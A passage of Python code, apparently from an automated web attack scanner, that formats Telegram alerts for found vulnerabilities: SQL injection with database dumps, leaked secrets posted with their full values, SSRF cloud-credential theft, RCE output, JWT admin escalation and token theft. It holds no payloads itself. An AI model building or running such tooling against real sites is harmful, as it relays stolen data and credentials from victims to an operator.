                tables_str = ", ".join(details["tables"])
                text += f"<b>Tables:</b> <code>{html.escape(tables_str)}</code>\n"
        
        # Show open ports in message
        if port_data:
            from urllib.parse import urlparse as _up
            _host = _up(url).hostname or url
            text += f"\n<b>🔌 Open Ports ({len(port_data)}):</b>\n"
            for pd in port_data[:15]:
                _p = pd.get('port', 0)
                _svc = pd.get('service', 'unknown')
                if _p == 21:
                    _banner = pd.get('banner', '')
                    text += f"  • 📁 :{_p} FTP — <code>ftp://{_host}:{_p}</code>"
                    text += f" (anonymous login in progress)\n"
                    if _banner:
                        text += f"    Banner: <code>{html.escape(_banner[:80])}</code>\n"
                else:
                    text += f"  • :{_p} ({_svc})\n"
        
        text += (
            f"\n<b>Time:</b> {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#sqli #{dbms} #{injection_type}"
        )
        
        # Build port access inline buttons
        port_markup = None
        if port_data:
            try:
                from urllib.parse import urlparse as _urlparse
                _base = _urlparse(url).hostname or ""
                _HTTP = {80, 8000, 8001, 8008, 8080, 8081, 8888, 3000, 5000, 9090, 8180}
                _HTTPS = {443, 8443, 4443, 9443}
                _btns = []
                for pd in port_data:
                    _p = pd.get('port', 0)
                    _svc = pd.get('service', 'unknown')
                    if _p in _HTTPS:
                        _btns.append(InlineKeyboardButton(f"🔗 {_svc} :{_p}", url=f"https://{_base}:{_p}"))
                    elif _p in _HTTP:
                        _btns.append(InlineKeyboardButton(f"🔗 {_svc} :{_p}", url=f"http://{_base}:{_p}"))
                    elif _p == 21:
                        pass  # FTP: ftp:// not supported by Telegram buttons — shown in message text only
                    elif _p == 2082:
                        _btns.append(InlineKeyboardButton(f"⚙️ cPanel", url=f"http://{_base}:2082"))
                    elif _p == 2083:
                        _btns.append(InlineKeyboardButton(f"⚙️ cPanel SSL", url=f"https://{_base}:2083"))
                    elif _p == 2086:
                        _btns.append(InlineKeyboardButton(f"🛠 WHM", url=f"http://{_base}:2086"))
                    elif _p == 2087:
                        _btns.append(InlineKeyboardButton(f"🛠 WHM SSL", url=f"https://{_base}:2087"))
                    elif _p == 3306:
                        _btns.append(InlineKeyboardButton(f"🗄 MySQL :{_p}", url=f"http://{_base}:{_p}"))
                    elif _p == 5432:
                        _btns.append(InlineKeyboardButton(f"🐘 PgSQL :{_p}", url=f"http://{_base}:{_p}"))
                    elif _p == 27017:
                        _btns.append(InlineKeyboardButton(f"🍃 Mongo :{_p}", url=f"http://{_base}:{_p}"))
                    elif _p == 6379:
                        _btns.append(InlineKeyboardButton(f"⚡ Redis :{_p}", url=f"http://{_base}:{_p}"))
                if _btns:
                    rows = [_btns[i:i+2] for i in range(0, min(len(_btns), 20), 2)]
                    port_markup = InlineKeyboardMarkup(rows)
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass
        
        await self._send_message(text, reply_markup=port_markup)
        self._log_finding("sqli", url, _sev_label, _sev_score,
                          {"param": param, "dbms": dbms, "type": injection_type})

    async def report_data_dump(self, url: str, dbms: str, database: str,
                                tables: Dict[str, List[str]], 
                                row_counts: Dict[str, int],
                                saved_files: Dict[str, str]):
        """Report a completed data dump.
        
        Args:
            url: Source URL  
            dbms: Database type
            database: Database name
            tables: {table: [columns]}
            row_counts: {table: row_count}
            saved_files: {type: filepath}
        """
        self.stats.data_dumps += 1
        
        total_rows = sum(row_counts.values())

        # v7.0 F.2: severity scoring for dumps
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="sqli", data_found=True, dump_success=True,
        )
        
        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📦 <b>DATABASE DUMP COMPLETE</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Source:</b>   <code>{html.escape(url[:120])}</code>\n"
            f"<b>DBMS:</b>     {html.escape(dbms)}\n"
            f"<b>Database:</b> <code>{html.escape(database)}</code>\n\n"
            f"<b>📊 Summary:</b>\n"
            f"   Tables: {len(tables)}\n"
            f"   Rows:   {total_rows:,}\n\n"
        )
        
        # Table summary
        for table, columns in tables.items():
            count = row_counts.get(table, 0)
            cols_str = ", ".join(columns)
            text += f"📋 <b>{html.escape(table)}</b> ({count} rows)\n"
            text += f"   <i>{html.escape(cols_str)}</i>\n"
        
        # Saved files
        if saved_files:
            text += "\n\n<b>Saved Files:</b>\n"
            for ftype, fpath in saved_files.items():
                text += f"  📁 {html.escape(ftype)}: <code>{html.escape(fpath)}</code>\n"
        
        text += f"\n#datadump #{dbms} #{self.stats.data_dumps}"
        
        await self._send_long_message(text)
        self._log_finding("data_dump", url, _sev_label, _sev_score,
                          {"dbms": dbms, "database": database, "tables": len(tables),
                           "rows": total_rows})

    async def report_secret(self, url: str, secret_type: str, 
                            secret_name: str, secret_value: str,
                            category: str = ""):
        """Report a found secret/key.
        
        Args:
            url: Source URL
            secret_type: Type identifier
            secret_name: Human-readable name
            secret_value: The actual value
            category: Category (gateway, cloud, database, etc.)
        """
        # v9.5: Dedup by URL + secret type + value prefix
        if self._dedup_key("secret", url, f"{secret_type}|{secret_value[:20]}"):
            return

        self.stats.secrets_found += 1
        
        category_icons = {
            "gateway": "🔑",
            "cloud": "☁️",
            "database": "🗄️",
            "api": "🔗",
            "credential": "🔐",
        }
        icon = category_icons.get(category, "📌")

        # v7.0 F.2: severity scoring
        _is_key = category in ("gateway", "credential", "database")
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="default", secret_key=_is_key, data_found=True,
        )
        
        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"{icon} <b>SECRET FOUND</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>     {html.escape(secret_name)}\n"
            f"<b>Category:</b> {html.escape(category)}\n"
            f"<b>Value:</b>    <code>{html.escape(secret_value)}</code>\n"
            f"<b>Source:</b>   <code>{html.escape(url[:120])}</code>\n"
            f"<b>Time:</b>     {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#{secret_type} #{category}"
        )
        
        await self._send_message(text)
        await self._send_to_findings_group(text)
        self._log_finding("secret", url, _sev_label, _sev_score,
                          {"type": secret_type, "category": category})

    # ──────────────────────────────────────────────────────────
    # v7.4: Vulnerability-specific reporters
    # ──────────────────────────────────────────────────────────

    async def report_xss(self, url: str, param: str, xss_type: str,
                         context: str, payload: str, confidence: float,
                         evidence: str = "", waf_bypassed: str = ""):
        """Report XSS vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="xss", waf_bypassed=bool(waf_bypassed),
        )

        type_icons = {
            "reflected": "🪞", "dom": "🌐", "stored": "💾", "blind": "👁️",
        }
        icon = type_icons.get(xss_type, "⚡")

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"{icon} <b>XSS VULNERABILITY</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>       {html.escape(xss_type.upper())}\n"
            f"<b>Context:</b>    {html.escape(context)}\n"
            f"<b>Parameter:</b>  <code>{html.escape(param)}</code>\n"
            f"<b>Payload:</b>    <code>{html.escape(payload[:100])}</code>\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if waf_bypassed:
            text += f"<b>WAF Bypass:</b> {html.escape(waf_bypassed)}\n"
        if evidence:
            text += f"<b>Evidence:</b>   <code>{html.escape(evidence[:150])}</code>\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#xss #{xss_type} #{context}"
        )

        await self._send_message(text)
        self.stats.xss_found += 1
        self._log_finding("xss", url, _sev_label, _sev_score,
                          {"type": xss_type, "param": param, "context": context})

    async def report_ssrf(self, url: str, param: str, ssrf_type: str,
                          payload: str, evidence: str = "",
                          cloud_provider: str = "", target_reached: str = "",
                          confidence: float = 0.0):
        """Report SSRF vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="ssrf", data_found=bool(cloud_provider),
        )

        type_icons = {
            "cloud_meta": "☁️", "aws_cred_theft": "🔑", "gcp_token_theft": "🔑",
            "gopher_redis": "🗄️", "internal_portscan": "🔍", "dns_rebinding": "🌐",
        }
        icon = type_icons.get(ssrf_type, "🎯")

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"{icon} <b>SSRF VULNERABILITY</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>       {html.escape(ssrf_type)}\n"
            f"<b>Parameter:</b>  <code>{html.escape(param)}</code>\n"
            f"<b>Payload:</b>    <code>{html.escape(payload[:100])}</code>\n"
            f"<b>Target:</b>     {html.escape(target_reached[:80])}\n"
        )
        if cloud_provider:
            text += f"<b>Cloud:</b>      {html.escape(cloud_provider.upper())}\n"
        text += (
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if evidence:
            text += f"<b>Evidence:</b>   <code>{html.escape(evidence[:200])}</code>\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#ssrf #{ssrf_type}"
        )

        await self._send_message(text)
        self.stats.ssrf_found += 1
        self._log_finding("ssrf", url, _sev_label, _sev_score,
                          {"type": ssrf_type, "param": param, "cloud": cloud_provider})

    async def report_ssti(self, url: str, param: str, engine: str,
                          payload: str, rce_possible: bool = False,
                          rce_output: str = "", confidence: float = 0.0):
        """Report SSTI vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="ssti", data_found=rce_possible,
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🧪 <b>SSTI VULNERABILITY</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Engine:</b>     {html.escape(engine)}\n"
            f"<b>Parameter:</b>  <code>{html.escape(param)}</code>\n"
            f"<b>RCE:</b>        {'✅ CONFIRMED' if rce_possible else '❌ Not confirmed'}\n"
            f"<b>Payload:</b>    <code>{html.escape(payload[:100])}</code>\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if rce_output:
            text += f"<b>RCE Output:</b> <code>{html.escape(rce_output[:200])}</code>\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#ssti #{engine} {'#rce' if rce_possible else ''}"
        )

        await self._send_message(text)
        self.stats.ssti_found += 1
        self._log_finding("ssti", url, _sev_label, _sev_score,
                          {"engine": engine, "rce": rce_possible, "param": param})

    async def report_lfi(self, url: str, param: str, lfi_type: str,
                         payload: str, files_read: int = 0,
                         secrets_found: int = 0, evidence: str = "",
                         confidence: float = 0.0):
        """Report LFI/Path Traversal vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="lfi", data_found=files_read > 0, secret_key=secrets_found > 0,
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📂 <b>LFI / PATH TRAVERSAL</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>       {html.escape(lfi_type)}\n"
            f"<b>Parameter:</b>  <code>{html.escape(param)}</code>\n"
            f"<b>Payload:</b>    <code>{html.escape(payload[:100])}</code>\n"
            f"<b>Files Read:</b> {files_read}\n"
            f"<b>Secrets:</b>    {secrets_found}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if evidence:
            text += f"<b>Evidence:</b>   <code>{html.escape(evidence[:200])}</code>\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#lfi #{lfi_type}"
        )

        await self._send_message(text)
        self.stats.lfi_found += 1
        self._log_finding("lfi", url, _sev_label, _sev_score,
                          {"type": lfi_type, "param": param, "files_read": files_read,
                           "secrets": secrets_found})

    async def report_xxe(self, url: str, param: str, xxe_type: str,
                         payload: str, data_extracted: str = "",
                         confidence: float = 0.0):
        """Report XXE vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="xxe", data_found=bool(data_extracted),
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📋 <b>XXE VULNERABILITY</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>       {html.escape(xxe_type)}\n"
            f"<b>Parameter:</b>  <code>{html.escape(param)}</code>\n"
            f"<b>Payload:</b>    <code>{html.escape(payload[:100])}</code>\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if data_extracted:
            text += f"<b>Data:</b>       <code>{html.escape(data_extracted[:200])}</code>\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#xxe #{xxe_type}"
        )

        await self._send_message(text)
        self.stats.xxe_found += 1
        self._log_finding("xxe", url, _sev_label, _sev_score,
                          {"type": xxe_type, "param": param})

    async def report_dir_fuzz(self, url: str, hits: int,
                              sensitive: int = 0, api_specs: int = 0,
                              secrets_found: int = 0, technology: str = ""):
        """Report directory fuzzing results."""
        if hits == 0:
            return

        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="dir_fuzz", data_found=sensitive > 0, secret_key=secrets_found > 0,
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📁 <b>DIRECTORY FUZZING</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Total Hits:</b>  {hits}\n"
            f"<b>Sensitive:</b>   {sensitive}\n"
            f"<b>API Specs:</b>   {api_specs}\n"
            f"<b>Secrets:</b>     {secrets_found}\n"
        )
        if technology:
            text += f"<b>Technology:</b>  {html.escape(technology)}\n"
        text += (
            f"<b>Target:</b>      <code>{html.escape(url[:120])}</code>\n"
            f"<b>Time:</b>        {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#dirfuzz"
        )

        await self._send_message(text)
        self._log_finding("dir_fuzz", url, _sev_label, _sev_score,
                          {"hits": hits, "sensitive": sensitive, "secrets": secrets_found})

    async def report_deser(self, url: str, technique: str,
                           payload: str = "", rce_confirmed: bool = False,
                           rce_output: str = "", confidence: float = 0.0,
                           severity: str = ""):
        """Report insecure deserialization vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="deserialization", data_found=bool(rce_output),
            secret_key=rce_confirmed,
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💣 <b>DESERIALIZATION VULNERABILITY</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Technique:</b>  {html.escape(technique)}\n"
            f"<b>Payload:</b>    <code>{html.escape(payload[:100])}</code>\n"
            f"<b>RCE:</b>        {'✅ CONFIRMED' if rce_confirmed else '❌ Unconfirmed'}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if rce_output:
            text += f"<b>Output:</b>     <code>{html.escape(rce_output[:200])}</code>\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#deser #{technique.replace(' ', '_')}"
        )

        await self._send_message(text)
        self.stats.deser_found += 1
        self._log_finding("deserialization", url, _sev_label, _sev_score,
                          {"technique": technique, "rce_confirmed": rce_confirmed})

    async def report_smuggling(self, url: str, technique: str,
                               server_info: str = "",
                               desync_confirmed: bool = False,
                               confidence: float = 0.0,
                               evidence: str = "",
                               severity: str = ""):
        """Report HTTP request smuggling vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="smuggling", data_found=desync_confirmed,
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🚨 <b>HTTP REQUEST SMUGGLING</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Technique:</b>  {html.escape(technique)}\n"
            f"<b>Server:</b>     {html.escape(server_info or 'unknown')}\n"
            f"<b>Desync:</b>     {'✅ CONFIRMED' if desync_confirmed else '⚠️ Timing-only'}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if evidence:
            text += f"<b>Evidence:</b>   {html.escape(evidence[:200])}\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#smuggling #{technique.replace(' ', '_')}"
        )

        await self._send_message(text)
        self.stats.smuggling_found += 1
        self._log_finding("smuggling", url, _sev_label, _sev_score,
                          {"technique": technique, "desync_confirmed": desync_confirmed,
                           "server": server_info})

    async def report_nosql(self, url: str, parameter: str, nosql_type: str,
                           dbms: str = "", payload: str = "",
                           data_leaked: str = "", evidence: str = "",
                           confidence: float = 0.0, severity: str = ""):
        """Report NoSQL injection vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="nosql", data_found=bool(data_leaked),
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🍃 <b>NOSQL INJECTION</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Parameter:</b>  {html.escape(parameter)}\n"
            f"<b>Type:</b>       {html.escape(nosql_type)}\n"
            f"<b>DBMS:</b>       {html.escape(dbms or 'unknown')}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if payload:
            text += f"<b>Payload:</b>    <code>{html.escape(payload[:100])}</code>\n"
        if data_leaked:
            text += f"<b>Data:</b>       <code>{html.escape(data_leaked[:200])}</code>\n"
        if evidence:
            text += f"<b>Evidence:</b>   {html.escape(evidence[:200])}\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#nosql #{dbms.replace(' ', '_') if dbms else 'unknown'}"
        )

        await self._send_message(text)
        self.stats.nosql_found += 1
        self._log_finding("nosql", url, _sev_label, _sev_score,
                          {"parameter": parameter, "nosql_type": nosql_type,
                           "dbms": dbms, "data_leaked": bool(data_leaked)})

    async def report_prototype(self, url: str, technique: str,
                               vector: str = "", rce_confirmed: bool = False,
                               rce_output: str = "",
                               privesc_confirmed: bool = False,
                               confidence: float = 0.0, severity: str = ""):
        """Report prototype pollution vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="prototype", data_found=rce_confirmed or privesc_confirmed,
            secret_key=rce_confirmed,
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"☢️ <b>PROTOTYPE POLLUTION</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Technique:</b>  {html.escape(technique)}\n"
            f"<b>Vector:</b>     {html.escape(vector[:150])}\n"
            f"<b>RCE:</b>        {'✅ CONFIRMED' if rce_confirmed else '❌ Unconfirmed'}\n"
            f"<b>Privesc:</b>    {'✅ CONFIRMED' if privesc_confirmed else '❌ Unconfirmed'}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if rce_output:
            text += f"<b>Output:</b>     <code>{html.escape(rce_output[:200])}</code>\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#prototype_pollution #{technique.replace(' ', '_')[:30]}"
        )

        await self._send_message(text)
        self.stats.prototype_found += 1
        self._log_finding("prototype_pollution", url, _sev_label, _sev_score,
                          {"technique": technique, "rce_confirmed": rce_confirmed,
                           "privesc_confirmed": privesc_confirmed})

    async def report_jwt(self, url: str, technique: str,
                         forged_verified: bool = False,
                         admin_escalated: bool = False,
                         confidence: float = 0.0,
                         details: str = "", severity: str = ""):
        """Report JWT token vulnerability."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="jwt", data_found=forged_verified,
            secret_key=admin_escalated,
        )

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🔑 <b>JWT TOKEN VULNERABILITY</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Technique:</b>  {html.escape(technique)}\n"
            f"<b>Verified:</b>   {'✅ TOKEN ACCEPTED' if forged_verified else '⚠️ Unverified'}\n"
            f"<b>Admin:</b>      {'✅ ESCALATED' if admin_escalated else '❌ No escalation'}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if details:
            text += f"<b>Details:</b>   {html.escape(details[:200])}\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#jwt #{technique.replace(' ', '_')[:30]}"
        )

        await self._send_message(text)
        self.stats.jwt_found += 1
        self._log_finding("jwt", url, _sev_label, _sev_score,
                          {"technique": technique, "forged_verified": forged_verified,
                           "admin_escalated": admin_escalated})

    # ═══════════════════════════════════════════════════════════════
    #   v7.7 Phase 3: GraphQL / CRLF / OOB / Redirect / CORS
    # ═══════════════════════════════════════════════════════════════

    async def report_graphql(self, url: str, vuln_type: str,
                             data_dumped: bool = False,
                             severity: str = "", confidence: float = 0.0,
                             details: str = ""):
        """Report GraphQL vulnerability with v2.0 exploitation context."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="graphql", data_found=data_dumped,
            dump_success=data_dumped,
        )
        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🔮 <b>GRAPHQL VULNERABILITY</b>\n"
            f"{_sev_emoji} Severity: {severity.upper() or _sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>       {html.escape(vuln_type)}\n"
            f"<b>Data Dump:</b>  {'✅ DATA EXTRACTED' if data_dumped else '❌ No dump'}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if details:
            text += f"<b>Details:</b>   {html.escape(details[:300])}\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#graphql #{vuln_type.replace(' ', '_')[:30]}"
        )
        await self._send_message(text)
        self.stats.graphql_found += 1
        self._log_finding("graphql", url, severity or _sev_label, _sev_score,
                          {"vuln_type": vuln_type, "data_dumped": data_dumped})

    async def report_crlf(self, url: str, crlf_type: str,
                          xss_confirmed: bool = False,
                          session_fixation: bool = False,
                          cache_poisoned: bool = False,
                          severity: str = "", confidence: float = 0.0,
                          details: str = ""):
        """Report CRLF injection with v2.0 exploitation chains."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="crlf", data_found=xss_confirmed,
            secret_key=session_fixation,
        )
        chains = []
        if xss_confirmed:
            chains.append("XSS ✅")
        if session_fixation:
            chains.append("SESSION-FIX ✅")
        if cache_poisoned:
            chains.append("CACHE-POISON ✅")
        chain_str = " | ".join(chains) if chains else "None"

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💉 <b>CRLF INJECTION</b>\n"
            f"{_sev_emoji} Severity: {severity.upper() or _sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>       {html.escape(crlf_type)}\n"
            f"<b>Chains:</b>     {chain_str}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if details:
            text += f"<b>Details:</b>   {html.escape(details[:300])}\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#crlf #{crlf_type.replace(' ', '_')[:30]}"
        )
        await self._send_message(text)
        self.stats.crlf_found += 1
        self._log_finding("crlf", url, severity or _sev_label, _sev_score,
                          {"crlf_type": crlf_type, "xss": xss_confirmed,
                           "session_fix": session_fixation, "cache_poison": cache_poisoned})

    async def report_oob(self, url: str, dbms: str, channel: str,
                         creds_dumped: bool = False,
                         files_read: bool = False,
                         severity: str = "", confidence: float = 0.0,
                         details: str = ""):
        """Report OOB SQLi with v2.0 credential dump / file-read context."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="oob", data_found=creds_dumped,
            dump_success=creds_dumped, secret_key=files_read,
        )
        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 <b>OOB SQL INJECTION</b>\n"
            f"{_sev_emoji} Severity: {severity.upper() or _sev_label} ({_sev_score}/10)\n\n"
            f"<b>DBMS:</b>       {html.escape(dbms)}\n"
            f"<b>Channel:</b>    {html.escape(channel)}\n"
            f"<b>Cred Dump:</b>  {'✅ CREDENTIALS EXTRACTED' if creds_dumped else '❌ No creds'}\n"
            f"<b>File Read:</b>  {'✅ FILES READ' if files_read else '❌ No files'}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if details:
            text += f"<b>Details:</b>   {html.escape(details[:300])}\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#oob_sqli #{dbms.replace(' ', '_')[:20]} #{channel.replace(' ', '_')[:20]}"
        )
        await self._send_message(text)
        self.stats.oob_found += 1
        self._log_finding("oob_sqli", url, severity or _sev_label, _sev_score,
                          {"dbms": dbms, "channel": channel,
                           "creds_dumped": creds_dumped, "files_read": files_read})

    async def report_redirect(self, url: str, redirect_type: str,
                              ssrf_confirmed: bool = False,
                              token_theft: bool = False,
                              severity: str = "", confidence: float = 0.0,
                              details: str = ""):
        """Report open redirect with v2.0 SSRF / OAuth token-theft chains."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="redirect", data_found=ssrf_confirmed,
            secret_key=token_theft,
        )
        chains = []
        if ssrf_confirmed:
            chains.append("SSRF ✅")
        if token_theft:
            chains.append("TOKEN-THEFT ✅")
        chain_str = " | ".join(chains) if chains else "None"

        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"↪️ <b>OPEN REDIRECT</b>\n"
            f"{_sev_emoji} Severity: {severity.upper() or _sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>       {html.escape(redirect_type)}\n"
            f"<b>Chains:</b>     {chain_str}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if details:
            text += f"<b>Details:</b>   {html.escape(details[:300])}\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#redirect #{redirect_type.replace(' ', '_')[:30]}"
        )
        await self._send_message(text)
        self.stats.redirect_found += 1
        self._log_finding("redirect", url, severity or _sev_label, _sev_score,
                          {"redirect_type": redirect_type, "ssrf": ssrf_confirmed,
                           "token_theft": token_theft})

    async def report_cors(self, url: str, cors_type: str,
                          poc_html: bool = False,
                          sensitive_endpoint: str = "",
                          severity: str = "", confidence: float = 0.0,
                          details: str = ""):
        """Report CORS misconfiguration with v2.0 PoC / sensitive-endpoint context."""
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="cors", data_found=bool(sensitive_endpoint),
            secret_key=(cors_type in ("preflight_auth_leak", "wildcard_creds")),
        )
        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🌍 <b>CORS MISCONFIGURATION</b>\n"
            f"{_sev_emoji} Severity: {severity.upper() or _sev_label} ({_sev_score}/10)\n\n"
            f"<b>Type:</b>       {html.escape(cors_type)}\n"
            f"<b>PoC HTML:</b>   {'✅ Generated' if poc_html else '❌ N/A'}\n"
            f"<b>Sens.EP:</b>    {html.escape(sensitive_endpoint[:60]) if sensitive_endpoint else 'N/A'}\n"
            f"<b>Confidence:</b> {confidence:.0%}\n"
            f"<b>URL:</b>        <code>{html.escape(url[:120])}</code>\n"
        )
        if details:
            text += f"<b>Details:</b>   {html.escape(details[:300])}\n"
        text += (
            f"<b>Time:</b>       {datetime.now().strftime('%H:%M:%S')}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"#cors #{cors_type.replace(' ', '_')[:30]}"
        )
        await self._send_message(text)
        self.stats.cors_found += 1
        self._log_finding("cors", url, severity or _sev_label, _sev_score,
                          {"cors_type": cors_type, "poc_html": poc_html,
                           "sensitive_endpoint": sensitive_endpoint})

    async def report_status(self, extra_info: Dict = None):
        """Send periodic status update.
        
        Args:
            extra_info: Additional info to include
        """
        uptime = datetime.now() - datetime.fromisoformat(self.stats.start_time)
